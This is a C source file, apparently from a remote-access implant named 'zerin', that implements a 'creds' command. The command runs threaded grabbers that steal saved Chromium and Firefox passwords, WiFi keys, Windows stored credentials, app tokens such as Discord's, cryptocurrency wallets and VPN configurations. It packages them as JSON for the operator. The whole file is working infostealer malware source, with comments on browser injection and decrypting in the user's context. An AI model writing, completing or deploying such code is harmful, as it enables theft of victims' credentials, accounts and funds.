#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

/* ── Credential recovery orchestrator ──────────────────────────────────
   Calls each sub-grabber and assembles the final JSON output.
   Each grabber runs in its own thread with a timeout to prevent hangs.
   Runs as the logged-in user (not SYSTEM) for DPAPI access. */

/* Forward declarations of sub-grabbers */
extern void creds_grab_chromium(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_firefox(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_wifi(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_windows(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_apps(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_wallets(json_buf_t *j, json_buf_t *errors);
extern void creds_grab_vpn(json_buf_t *j, json_buf_t *errors);

/* Check if running as SYSTEM (DPAPI won't work) */
static int is_system_account(void) {
    char username[256] = "";
    DWORD usize = sizeof(username);
    GetUserNameA(username, &usize);
    return (_stricmp(username, "SYSTEM") == 0);
}

/* ── Per-grabber thread timeout wrapper ────────────────────────────── */

typedef struct {
    void (*fn)(json_buf_t *, json_buf_t *);
    json_buf_t j;       /* grabber's own JSON buffer */
    json_buf_t errors;  /* grabber's own error buffer */
} grabber_ctx_t;

static DWORD WINAPI grabber_thread_fn(LPVOID arg) {
    grabber_ctx_t *ctx = (grabber_ctx_t *)arg;
    ctx->fn(&ctx->j, &ctx->errors);
    return 0;
}

/*  Run a single grabber with a timeout.
    - Allocates isolated buffers for the grabber thread.
    - If the grabber completes in time, merges output into main buffers.
    - If it times out, writes the fallback_key as an empty array and
      records a timeout error.
    - TerminateThread is NOT used (heap corruption risk). Instead, the
      hung thread is detached — it may leak but the command returns. */
static void run_grabber(void (*fn)(json_buf_t *, json_buf_t *),
                        json_buf_t *main_j, json_buf_t *main_errors,
                        const char *fallback_key, DWORD timeout_ms) {
    /* Allocate isolated context on the heap (thread needs stable pointers) */
    grabber_ctx_t *ctx = (grabber_ctx_t *)calloc(1, sizeof(grabber_ctx_t));
    if (!ctx) {
        jb_begin_arr(main_j, fallback_key);
        jb_end_arr(main_j);
        jb_add_error(main_errors, fallback_key, "alloc failed");
        return;
    }
    ctx->fn = fn;
    ctx->j = jb_init(16384);
    ctx->errors = jb_init(1024);

    if (!ctx->j.buf || !ctx->errors.buf) {
        free(ctx->j.buf);
        free(ctx->errors.buf);
        free(ctx);
        jb_begin_arr(main_j, fallback_key);
        jb_end_arr(main_j);
        jb_add_error(main_errors, fallback_key, "alloc failed");
        return;
    }

    /* Each grabber writes {"key":[...]} — start with { */
    jb_char(&ctx->j, '{');
    /* Error buffer starts as array */
    jb_char(&ctx->errors, '[');

    HANDLE hThread = CreateThread(NULL, 0, grabber_thread_fn, ctx, 0, NULL);
    if (!hThread) {
        free(ctx->j.buf);
        free(ctx->errors.buf);
        free(ctx);
        jb_begin_arr(main_j, fallback_key);
        jb_end_arr(main_j);
        jb_add_error(main_errors, fallback_key, "thread failed");
        return;
    }

    DWORD wait = WaitForSingleObject(hThread, timeout_ms);
    if (wait == WAIT_TIMEOUT) {
        /* Grabber hung. Don't TerminateThread (unsafe). Just abandon it.
           The thread's heap allocations leak but the creds command returns. */
        CloseHandle(hThread);
        /* Write empty section for this grabber */
        jb_begin_arr(main_j, fallback_key);
        jb_end_arr(main_j);
        jb_add_error(main_errors, fallback_key, "timed out");
        /* Don't free ctx — the thread may still be using it */
        return;
    }
    CloseHandle(hThread);

    /* Grabber completed — close the wrapper object that run_grabber opened.
       The grabber writes content like "key":[...], "key2":{...} into the buffer
       that was seeded with '{'. We close it here so the buffer is always {..}. */
    jb_char(&ctx->j, '}');

    /* Merge its JSON into main buffer.
       ctx->j.buf is now reliably: {"section_name":[...],...}
       We strip the outer { and } to get the inner content. */
    if (ctx->j.len > 2) {
        /* Add comma separator if needed */
        if (main_j->len > 0) {
            char last = main_j->buf[main_j->len - 1];
            if (last != '{' && last != '[' && last != ',')
                jb_char(main_j, ',');
        }
        /* Skip first '{' and last '}' */
        size_t inner_start = 1;
        size_t inner_end = ctx->j.len - 1;  /* always strip the closing '}' we just added */
        if (inner_end > inner_start) {
            size_t inner_len = inner_end - inner_start;
            if (jb_ensure(main_j, inner_len) == 0) {
                memcpy(main_j->buf + main_j->len, ctx->j.buf + inner_start, inner_len);
                main_j->len += inner_len;
                main_j->buf[main_j->len] = '\0';
            }
        }
    }

    /* Merge errors — ctx->errors.buf is: [{...},{...},...
       (no closing ], grabbers don't close the error array) */
    if (ctx->errors.len > 1) {  /* more than just '[' */
        /* Find content after the opening '[' */
        size_t err_start = 1;  /* skip '[' */
        size_t err_len = ctx->errors.len - err_start;
        if (err_len > 0) {
            /* Add comma if main errors already has content */
            if (main_errors->len > 1) {
                char last = main_errors->buf[main_errors->len - 1];
                if (last != '[' && last != ',')
                    jb_char(main_errors, ',');
            }
            if (jb_ensure(main_errors, err_len) == 0) {
                memcpy(main_errors->buf + main_errors->len,
                       ctx->errors.buf + err_start, err_len);
                main_errors->len += err_len;
                main_errors->buf[main_errors->len] = '\0';
            }
        }
    }

    free(ctx->j.buf);
    free(ctx->errors.buf);
    free(ctx);
}

int cmd_creds(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    /* DPAPI requires user context, not SYSTEM */
    if (is_system_account()) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("Credential recovery requires user context (running as SYSTEM)");
        return -1;
    }

    /* Main JSON buffer (starts at 64KB, can grow to 3MB) */
    json_buf_t j = jb_init(65536);
    if (!j.buf) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Failed to allocate JSON buffer");
        return -1;
    }

    /* Errors buffer — collected during grabbing */
    json_buf_t errors = jb_init(4096);
    if (!errors.buf) {
        free(j.buf);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Failed to allocate error buffer");
        return -1;
    }
    jb_char(&errors, '[');

    /* Begin main JSON object */
    jb_char(&j, '{');

    /* Run each grabber in a thread with timeout.
       Timeouts are generous enough for normal operation but prevent
       indefinite hangs from locked files, hung services, etc.

       Chromium: 45s  — ABK injection is slow (up to 7s per browser × 5)
       Firefox:  15s  — NSS_Init can be slow, has its own 5s sub-timeout
       WiFi:     15s  — netsh can be slow, has its own 10s sub-timeout
       Windows:  10s  — CredEnumerate is usually instant
       Apps:     30s  — Discord scanning reads large .ldb files
       Wallets:  15s  — file reads, usually fast
       VPN:      10s  — file reads, usually fast
    */
    run_grabber(creds_grab_chromium, &j, &errors, "chrome_passwords", 45000);
    run_grabber(creds_grab_firefox,  &j, &errors, "firefox_passwords", 15000);
    run_grabber(creds_grab_wifi,     &j, &errors, "wifi", 15000);
    run_grabber(creds_grab_windows,  &j, &errors, "windows_credentials", 10000);
    run_grabber(creds_grab_apps,     &j, &errors, "apps", 30000);
    run_grabber(creds_grab_wallets,  &j, &errors, "wallets", 15000);
    run_grabber(creds_grab_vpn,      &j, &errors, "vpn", 10000);

    /* Append errors array */
    jb_char(&errors, ']');
    jb_raw(&j, ",\"errors\":");
    jb_raw(&j, errors.buf);

    /* Close main object */
    jb_char(&j, '}');

    free(errors.buf);

    result->success = true;
    result->output = j.buf;  /* Ownership transferred */
    return 0;
}
